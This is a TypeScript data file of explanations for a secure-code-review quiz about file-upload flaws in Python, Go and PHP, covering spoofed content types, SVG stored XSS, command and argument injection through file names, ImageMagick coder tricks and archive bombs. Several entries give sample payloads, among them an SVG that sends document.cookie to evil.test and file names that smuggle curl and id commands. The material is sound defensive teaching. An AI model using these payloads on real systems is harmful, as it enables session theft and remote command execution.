import type { SnippetEnMap } from '../snippetEn'
const map: SnippetEnMap = {
  'python-upload-content-type-only-01': {
    title: 'Python (FastAPI): Validating an uploaded file only by the Content-Type header',
    hints: [
      'Where does FastAPI get the file.content_type value from?',
      'The Content-Type header in a multipart request is fully controlled by the client.',
      'Also await file.read() without a size limit loads the whole file into RAM (DoS).',
    ],
    explanation: {
      rootCause:
        'The file type check relies solely on the client Content-Type header, without analyzing the actual file content (magic bytes) and without re-encoding the image. There is also no file size limit.',
      exploitation:
        'The attacker sends HTML/JS or an executable file with a forged Content-Type: image/png header and bypasses the format filter.',
      fixNotes:
        'Check the file signature (magic bytes / libmagic) and re-encode images via Pillow/libvips to discard polyglots and malicious metadata.',
      interviewChecklist: [
        'Understand that file.content_type is controlled by the client',
        'Point out the need to check magic bytes and re-encode the image',
        'Note the absence of a size limit before await file.read()',
      ],
    },
  },
  'go-upload-multipart-header-02': {
    title: 'Go (net/http): Trusting the Content-Type multipart header without http.DetectContentType',
    hints: [
      'Can header.Header.Get("Content-Type") and the original header.Filename be trusted?',
      'In Go the first 512 bytes of a file must be checked via http.DetectContentType.',
      'Saving under the original name filepath.Base(header.Filename) also allows overwriting existing files and planting an arbitrary extension (for example, .html).',
    ],
    explanation: {
      rootCause:
        'Only the client Content-Type header of the multipart part is checked, and the file is saved with the original client name without analyzing the first bytes (http.DetectContentType / image.DecodeConfig) and without a size limit (MaxBytesReader).',
      exploitation:
        'The attacker uploads a file evil.html with Content-Type: image/png — the file is saved as evil.html and can be served to the browser as HTML (Stored XSS) or overwrite another receipt with the same name.',
      fixNotes:
        'Always check the real magic bytes (http.DetectContentType + a format decoder), generate a safe random name on the server and limit the upload size.',
      interviewChecklist: [
        'Point out the spoofing of header.Header.Get("Content-Type")',
        'Show the risk of saving with the original header.Filename (overwrite and extension swap)',
        'Propose http.MaxBytesReader + http.DetectContentType + a UUID name',
      ],
    },
  },
  'php-upload-files-type-only-03': {
    title: 'PHP: Checking $_FILES["type"] without content analysis via finfo',
    hints: [
      'Where does PHP populate the $uploadedFile["type"] key in the $_FILES array from?',
      '$_FILES["type"] comes directly from the HTTP Content-Type header sent by the browser/client.',
      'In PHP, to check the real MIME type of a file you need to use finfo(FILEINFO_MIME_TYPE).',
    ],
    explanation: {
      rootCause:
        'The function checks $uploadedFile["type"] from $_FILES, which is fully spoofed by the client in the multipart request, instead of analyzing the temporary file on disk.',
      exploitation:
        'The attacker uploads an arbitrary file (for example, a PHP script, HTML or a polyglot), specifying Content-Type: application/pdf, and successfully saves it to storage.',
      fixNotes:
        'For content checking in PHP use finfo(FILEINFO_MIME_TYPE) (or getimagesize / re-encoding via GD/Imagick for images).',
      interviewChecklist: [
        'Know that $_FILES["type"] does not check the file content',
        'Propose finfo(FILEINFO_MIME_TYPE) and image re-encoding',
      ],
    },
  },
  'python-flask-upload-extension-only-04': {
    title: 'Python (Flask): Validating an image only by file extension',
    hints: [
      'Does secure_filename + a .png/.jpg extension check guarantee the file is really an image?',
      'You can upload HTML/JS code or an executable file simply by naming it banner.png.',
      'Also saving under the name filename allows overwriting an existing banner.',
    ],
    explanation: {
      rootCause:
        'The check is limited to the file extension (ext in ALLOWED_EXTENSIONS), without checking the content (magic bytes) and without re-encoding the image. In addition, the file name is not randomized.',
      exploitation:
        'The attacker uploads arbitrary content (for example, an HTML polyglot or a malicious payload) with a .png extension, overwrites another static file with the same name, or exploits it if MIME-sniffing is present (without X-Content-Type-Options: nosniff).',
      fixNotes:
        'secure_filename protects only against Path Traversal in the file name, but does not check the content and does not prevent name collisions.',
      interviewChecklist: [
        'Understand that secure_filename protects against Path Traversal but not against content spoofing',
        'Point out the need for magic bytes / re-encoding (Pillow) and UUID names',
        'Note the importance of X-Content-Type-Options: nosniff',
      ],
    },
  },
  'go-upload-svg-inline-xss-05': {
    title: 'Go (net/http): Uploading SVG and serving it directly with Content-Type: image/svg+xml inline',
    hints: [
      'What can be contained inside an SVG file?',
      'SVG is an XML document supporting <script> tags, onload="..." and <foreignObject>.',
      'When served directly with image/svg+xml and Content-Disposition: inline on the main domain, the browser will execute JS in the origin context!',
    ],
    explanation: {
      rootCause:
        'The application accepts arbitrary SVG files without XML sanitization and serves them from the main domain with Content-Type: image/svg+xml and Content-Disposition: inline (moreover, it sets image/svg+xml even for .png).',
      exploitation:
        'The attacker uploads an SVG with `<svg xmlns="http://www.w3.org/2000/svg" onload="fetch(\'https://evil.test/?c=\'+document.cookie)">`. When the victim opens the logo link, the script runs in the application origin (Stored XSS).',
      fixNotes:
        'User SVG without strict sanitization and domain isolation is a classic Stored XSS vector.',
      interviewChecklist: [
        'Recognize Stored XSS via SVG (<script>, onload)',
        'Propose sanitization/conversion to raster or moving to a separate sandbox domain',
        'Mention Content-Disposition: attachment and CSP: default-src none / sandbox',
      ],
    },
  },
  'python-fastapi-svg-naive-check-06': {
    title: 'Python (FastAPI): Naive `<svg` check and serving without sanitization (Stored XSS)',
    hints: [
      'What does the check b"<svg" in data[:256].lower() allow to be uploaded?',
      'You can upload an evil.html file with the text `<!-- <svg --> <script>alert(1)</script>`, and FileResponse will serve it as text/html!',
      'Even a valid .svg without XML cleaning contains <script> / onload and gives Stored XSS.',
    ],
    explanation: {
      rootCause:
        'The check `b"<svg" in data[:256].lower()` lets arbitrary HTML files through, and the SVG itself is not cleaned of active elements (<script>, event handlers) and is served from the main domain via FileResponse.',
      exploitation:
        'The attacker uploads `xss.html` with `<!-- <svg --> <script>...</script>`, and `GET /icons/xss.html` serves a full text/html with script execution in the victim browser (Stored XSS).',
      fixNotes:
        'Never check the format via substring search (<svg) and never serve user .html/.svg from the main domain.',
      interviewChecklist: [
        'Show the substring <svg check bypass via an .html file',
        'Note Stored XSS in unsanitized SVG on the main domain',
        'Propose a separate sandbox domain + CSP + X-Content-Type-Options: nosniff',
      ],
    },
  },
  'php-upload-svg-finfo-xss-07': {
    title: 'PHP: Accepting SVG after finfo_file into a public folder without sanitization',
    hints: [
      'finfo_file correctly determined the file is image/svg+xml, but is it safe to put it straight into /public/badges/?',
      'The web server (Nginx/Apache) will serve .svg with Content-Type: image/svg+xml from the same domain.',
      'Inside the SVG there may be embedded JavaScript (Stored XSS).',
    ],
    explanation: {
      rootCause:
        'Although finfo_file checks the real MIME type, image/svg+xml is allowed in the $allowedMimes list, and it is saved straight into the web server public directory without XML sanitization and without domain isolation.',
      exploitation:
        'When opening the URL `/badges/badge_...svg` the browser executes `<script>` or `onload` inside the SVG in the context of the main site (session theft / CSRF actions).',
      fixNotes:
        'Checking magic bytes via finfo_file does not protect against Stored XSS in SVG — active formats (SVG, HTML) require sanitization or moving to a separate domain.',
      interviewChecklist: [
        'Understand that finfo_file does not check for the absence of <script> inside SVG',
        'Propose removing SVG (rasterizing) or sanitizing + serving from a separate domain',
      ],
    },
  },
  'go-upload-svg-fileserver-08': {
    title: 'Go (http.FileServer): Saving SVG into ./public without isolation headers',
    hints: [
      'What happens when a .svg file lands in ./public served via http.FileServer?',
      'http.FileServer will set Content-Type: image/svg+xml by the .svg extension without CSP and without Content-Disposition: attachment.',
      'In addition, only the file name suffix is checked, and the original name allows overwriting files in ./public.',
    ],
    explanation: {
      rootCause:
        'Files with the .svg extension are accepted without checking and sanitization, saved with the original name into the public directory ./public and served via http.FileServer from the main origin without isolation headers.',
      exploitation:
        'The attacker uploads a malicious SVG (or overwrites an existing theme icon in ./public), and when opening `/assets/evil.svg` in the browser Stored XSS fires on the main domain.',
      fixNotes:
        'Any directory with user uploads served by http.FileServer must be protected with CSP sandbox / nosniff headers or moved to a separate domain.',
      interviewChecklist: [
        'Point out Stored XSS when serving .svg via http.FileServer from the main domain',
        'Note file overwriting due to filepath.Base(hdr.Filename)',
        'Propose CSP sandbox, X-Content-Type-Options: nosniff or a separate domain',
      ],
    },
  },
  'python-imagemagick-shell-true-09': {
    title: 'Python (ImageMagick): Invoking convert via shell=True with the uploaded file name',
    hints: [
      'Does Path(original_filename).name protect against ;, |, $(), ` characters in the file name?',
      'No! These characters are allowed in file names on Linux/macOS.',
      'When passing cmd to subprocess.run(..., shell=True), OS Command Injection occurs.',
    ],
    explanation: {
      rootCause:
        'The file name from original_filename (after .name still containing arbitrary shell characters) is interpolated into the command line for subprocess.run(..., shell=True).',
      exploitation:
        'Uploading a file named `img.png;id>.txt` leads to arbitrary command execution on the server (OS Command Injection). Even without shell=True ImageMagick has delegate risks and coder swapping.',
      fixNotes:
        'Remove shell=True, never substitute user file names into commands and use safe processing libraries (Pillow/libvips) with a strict ImageMagick policy.xml.',
      interviewChecklist: [
        'Understand that Path.name does not remove shell metacharacters (;, $, |)',
        'Find OS Command Injection in subprocess.run(cmd, shell=True)',
        'Propose UUID names + dropping shell=True (or switching to Pillow)',
      ],
    },
  },
  'php-ffmpeg-shell-exec-10': {
    title: 'PHP (FFmpeg): Concatenating a video file name into a shell_exec call',
    hints: [
      'Does basename() remove command-line characters like ;, &&, $(...)?',
      'No, basename() only strips directory separators.',
      'Passing $inputPath to shell_exec($command) without escaping gives OS Command Injection.',
    ],
    explanation: {
      rootCause:
        'The file name from $videoUpload["name"] after basename() is substituted directly into the shell_exec() command string without escapeshellarg() and without replacing it with a random name.',
      exploitation:
        'By passing a file name `video;curl https://evil.test/?k=$(id);.mp4`, the attacker gets remote command execution (RCE) on the transcoding server.',
      fixNotes:
        'Generate random file names on the server instead of the user name, always use escapeshellarg() (or proc_open with an argument array) and restrict FFmpeg protocols (-protocol_whitelist file).',
      interviewChecklist: [
        'Find OS Command Injection in shell_exec($command)',
        'Note the insufficiency of basename() for protection against shell injections',
        'Propose UUID names, escapeshellarg() and -protocol_whitelist in FFmpeg',
      ],
    },
  },
  'go-ffmpeg-argument-protocol-injection-11': {
    title: 'Go (FFmpeg): Passing a user name to exec.Command without protection against flags and protocols',
    hints: [
      'exec.Command does not start a shell, but what risks remain when passing cleanName and outName to FFmpeg?',
      '1) If outName starts with a dash (-), FFmpeg will treat it as a flag! 2) Inside the input file (HLS/m3u8/concat) or name FFmpeg supports network protocols (http://, concat:, subfile:).',
      'Use a random file name without a leading dash and the -protocol_whitelist file flag.',
    ],
    explanation: {
      rootCause:
        'Despite the absence of a shell, the user name cleanName is passed to FFmpeg without a guaranteed safe name (Argument Injection risk via a leading dash in outName) and without protocol restriction (-protocol_whitelist).',
      exploitation:
        'A file name like `-filter_complex ...` or a malicious media file (for example, an HLS playlist disguised as audio) makes FFmpeg perform network requests (SSRF) or read local files via concat/subfile.',
      fixNotes:
        'When working with FFmpeg use generated UUID names, -protocol_whitelist file (forbidding http/https/concat/tcp) and run the transcoder in an isolated container without network.',
      interviewChecklist: [
        'Understand the difference between Command Injection and Argument Injection (leading "-")',
        'Know about SSRF / LFI in FFmpeg (HLS/m3u8, concat) and protection via -protocol_whitelist file',
        'Recommend UUID file names instead of userFilename',
      ],
    },
  },
  'python-imagemagick-coder-prefix-12': {
    title: 'Python (ImageMagick): Invoking magick without pinning the coder and without flag protection',
    hints: [
      'What does the syntax `ephemeral:/tmp/x` or `msl:/etc/passwd` or `caption:@/etc/passwd` mean in ImageMagick?',
      'ImageMagick interprets colon prefixes (`coder:path`) and files starting with `@` or `-`!',
      'Even in a subprocess.run argument list without shell=True the attacker can swap the coder or pass a flag.',
    ],
    explanation: {
      rootCause:
        'Untrusted clean_input and clean_output names are passed to the `magick` CLI without replacing them with UUID names and without an explicit coder prefix (for example, `png:input.bin`).',
      exploitation:
        'Passing a name like `text:@/etc/passwd`, `ephemeral:...` or starting with `-` allows reading local files, deleting files or swapping ImageMagick options (Argument / Coder Injection).',
      fixNotes:
        'Pin the ImageMagick coder with an explicit prefix (`png:`, `jpg:`), do not pass user names and disable dangerous coders (MSL, MVG, SVG, PDF, HTTPS) in `policy.xml`.',
      interviewChecklist: [
        'Know about ImageMagick argument parsing quirks (`coder:file`, `@file`, leading `-`)',
        'Propose UUID names + an explicit format prefix (`png:...`)',
        'Mention configuring ImageMagick `policy.xml`',
      ],
    },
  },
  'python-zip-extractall-bomb-13': {
    title: 'Python (FastAPI / zipfile): Extracting via extractall() without a size limit (Zip Bomb)',
    hints: [
      'The compressed archive size is limited to 5 MB. But how much data can there be after extraction?',
      'A Zip Bomb (for example, 42.zip) of 5 MB can unpack into tens of gigabytes and fill the disk (DoS).',
      'Also the number of files is not limited (inodes exhaustion) and the compression ratio is not checked.',
    ],
    explanation: {
      rootCause:
        'Only the compressed file size (5 MB) is checked, after which zf.extractall() is called without controlling the total volume of actually extracted bytes and the number of entries.',
      exploitation:
        'The attacker uploads a 5-megabyte Zip Bomb that expands into gigabytes of zeros on extractall(), exhausting the disk (/tmp) and causing denial of service (DoS).',
      fixNotes:
        'Do not rely only on `ZipInfo.file_size` (it can be forged in the header) — count the actually read bytes during streaming and limit the number of entries.',
      interviewChecklist: [
        'Recognize a Zip Bomb when only the compressed size is checked',
        'Point out that you need to count the real byte stream during extraction, not just the file_size header',
        'Limit the number of files in the archive and check paths (Zip Slip)',
      ],
    },
  },
  'go-zip-iocopy-no-limit-14': {
    title: 'Go (archive/zip): Extracting via io.Copy(out, rc) without io.LimitReader (Zip Bomb)',
    hints: [
      'Zip Slip protection (strings.HasPrefix) is present here, but what happens when extracting a Zip Bomb?',
      'io.Copy(out, rc) copies an unbounded byte stream from the compressed entry.',
      'Use io.LimitReader(rc, remainingQuota + 1) and limit len(reader.File).',
    ],
    explanation: {
      rootCause:
        'Although the function has a path check (anti-Zip-Slip), io.Copy(out, rc) extracts each file without a limit on the total data volume and the number of entries in reader.File.',
      exploitation:
        'A malicious ZIP archive with a high compression ratio (or thousands of small files) will lead to disk space or inode exhaustion (DoS).',
      fixNotes:
        'Use io.CopyN / io.LimitReader with a total byte budget for the whole archive and limit the maximum number of files in reader.File.',
      interviewChecklist: [
        'Note the presence of Zip Slip protection but the absence of Zip Bomb protection',
        'Show the use of io.CopyN / io.LimitReader with an overall byte limit',
        'Limit the number of entries (len(reader.File))',
      ],
    },
  },
  'php-ziparchive-extractto-15': {
    title: 'PHP (ZipArchive): Calling extractTo() without quota checks (Zip Bomb) and entry names',
    hints: [
      'Is the check filesize($zipFilePath) <= 10 MB before $zip->extractTo() enough?',
      'No: 10 MB of compressed archive can unpack into gigabytes (Zip Bomb), and the number of files is unlimited.',
      'In addition, extractTo() does not check symlinks and entry paths for ../ (depending on the libzip version).',
    ],
    explanation: {
      rootCause:
        'Only the compressed ZIP file size (10 MB) is checked, after which $zip->extractTo() extracts all entries without controlling the total extracted size, the number of files and path/symlink safety.',
      exploitation:
        'The attacker uploads a Zip Bomb of < 10 MB and fills the entire server disk (DoS), or, if there are vulnerable entries with ../ / symlinks, escapes $targetDirectory.',
      fixNotes:
        'Abandon blind extractTo(): check names, limit files and read content via getStream() streams with a strict counter of extracted bytes.',
      interviewChecklist: [
        'Point out the Zip Bomb (only the compressed size filesize was checked)',
        'Note the need to check the number of files and the real byte stream via getStream()',
        'Mention checking entry paths (Zip Slip) and refusing symlinks',
      ],
    },
  },
  'python-tarfile-copyfileobj-bomb-16': {
    title: 'Python (tarfile): Streaming extraction via shutil.copyfileobj without a size limit',
    hints: [
      'Here member.isfile() and base in dest.parents are checked, but what about size and number of files?',
      'Gzip compression compresses zeros very well (~1000:1), so a small .tar.gz can unpack into gigabytes.',
      'shutil.copyfileobj(src, dst) copies the stream to the end without quota accounting, and tar.getmembers() loads all headers into memory.',
    ],
    explanation: {
      rootCause:
        'Streaming extraction via shutil.copyfileobj(src, dst) limits neither the size of a single file, nor the total volume of extracted bytes, nor the maximum number of entries in the archive (DoS via tar.gz bomb).',
      exploitation:
        'The attacker uploads a compressed .tar.gz file containing a sparse or zero-filled file of tens of gigabytes, and completely exhausts disk space (or memory via a million entries in getmembers()).',
      fixNotes:
        'Replace shutil.copyfileobj with chunked reading with an overall byte limit and limit the number of entries in the archive.',
      interviewChecklist: [
        'Recognize DoS (gzip/tar bomb) in shutil.copyfileobj without a quota',
        'Point out memory consumption in tar.getmembers() with a million small entries',
        'Propose a chunked read loop with an overall byte counter and a file limit',
      ],
    },
  },
  'go-safe-cmdi-ffmpeg-03': {
    title: 'Go (transcoder): Converting an uploaded audio file to MP3',
    hints: [
      'Check the storedName format, the ./ prefix before the name and the FFmpeg parameters.',
      'uuidFileRe allows only [a-f0-9-] and .wav, and -protocol_whitelist file forbids http/concat.',
      'Also a context timeout and a ./ prefix are added, excluding Argument Injection.',
    ],
    explanation: {
      rootCause:
        'This code is SAFE against Command Injection, Argument Injection and network SSRF via FFmpeg.',
      exploitation:
        'The strict regex excludes shell characters, ../ and leading dashes, and -protocol_whitelist file blocks FFmpeg from accessing external or local network protocols.',
      fixNotes:
        'A good example of a correctly protected external CLI utility FFmpeg: file name allowlist + ./ prefix + -protocol_whitelist file + timeout.',
      interviewChecklist: [
        'Confirm the absence of a shell and flag protection (uuidFileRe + ./)',
        'Note -protocol_whitelist file against SSRF inside media containers',
      ],
    },
  },
  'go-safe-zip-limits-17': {
    title: 'Go (archive/zip): Extracting an uploaded document package',
    hints: [
      'Check three classic archive extraction bugs at once: Zip Slip, symlinks and Zip Bomb.',
      'Here f.Mode()&os.ModeSymlink, the path via cleanDest + os.PathSeparator and the number of files are checked.',
      'io.CopyN(..., remaining+1) counts the real byte stream (not trusting the UncompressedSize64 header).',
    ],
    explanation: {
      rootCause:
        'This code is SAFE against Zip Slip, symlink attacks and Zip Bomb.',
      exploitation:
        'An attempt to escape via ../ is blocked by the path check with os.PathSeparator, symlinks are rejected, and extracting more than 32 MB (or more than 200 files) is immediately stopped by actually read bytes.',
      fixNotes:
        'An excellent example of comprehensive archive protection in Go: Zip Slip + symlink check + maxZipFiles + io.CopyN.',
      interviewChecklist: [
        'Check Zip Slip protection (HasPrefix + os.PathSeparator)',
        'Note the blocking of os.ModeSymlink',
        'Confirm control of the real stream via io.CopyN, not header metadata',
      ],
    },
  },
  'python-safe-upload-magic-pillow-25': {
    title: 'Python (FastAPI): Uploading and saving a user avatar',
    hints: [
      'Does this code trust the file.content_type header or the original file.filename?',
      'No: the format is determined by the Pillow decoder (img.format), the file is re-encoded via clean_img.save(), and the name is generated via uuid4().',
      'Also the maximum read size is limited (5 MB).',
    ],
    explanation: {
      rootCause:
        'This code is SAFE against Content-Type bypass, SVG/HTML polyglot uploads and Path Traversal.',
      exploitation:
        'Spoofing Content-Type or the extension will not work, because Pillow decodes the pixels and re-saves a clean image into a new file under a random UUID name.',
      fixNotes:
        'Decoding and re-encoding the image combined with a UUID name is a reliable standard for user image uploads.',
      interviewChecklist: [
        'Confirm the real format check via Pillow (not Content-Type)',
        'Note re-encoding (resetting polyglots/EXIF) and a UUID file name',
      ],
    },
  },
}
export default map
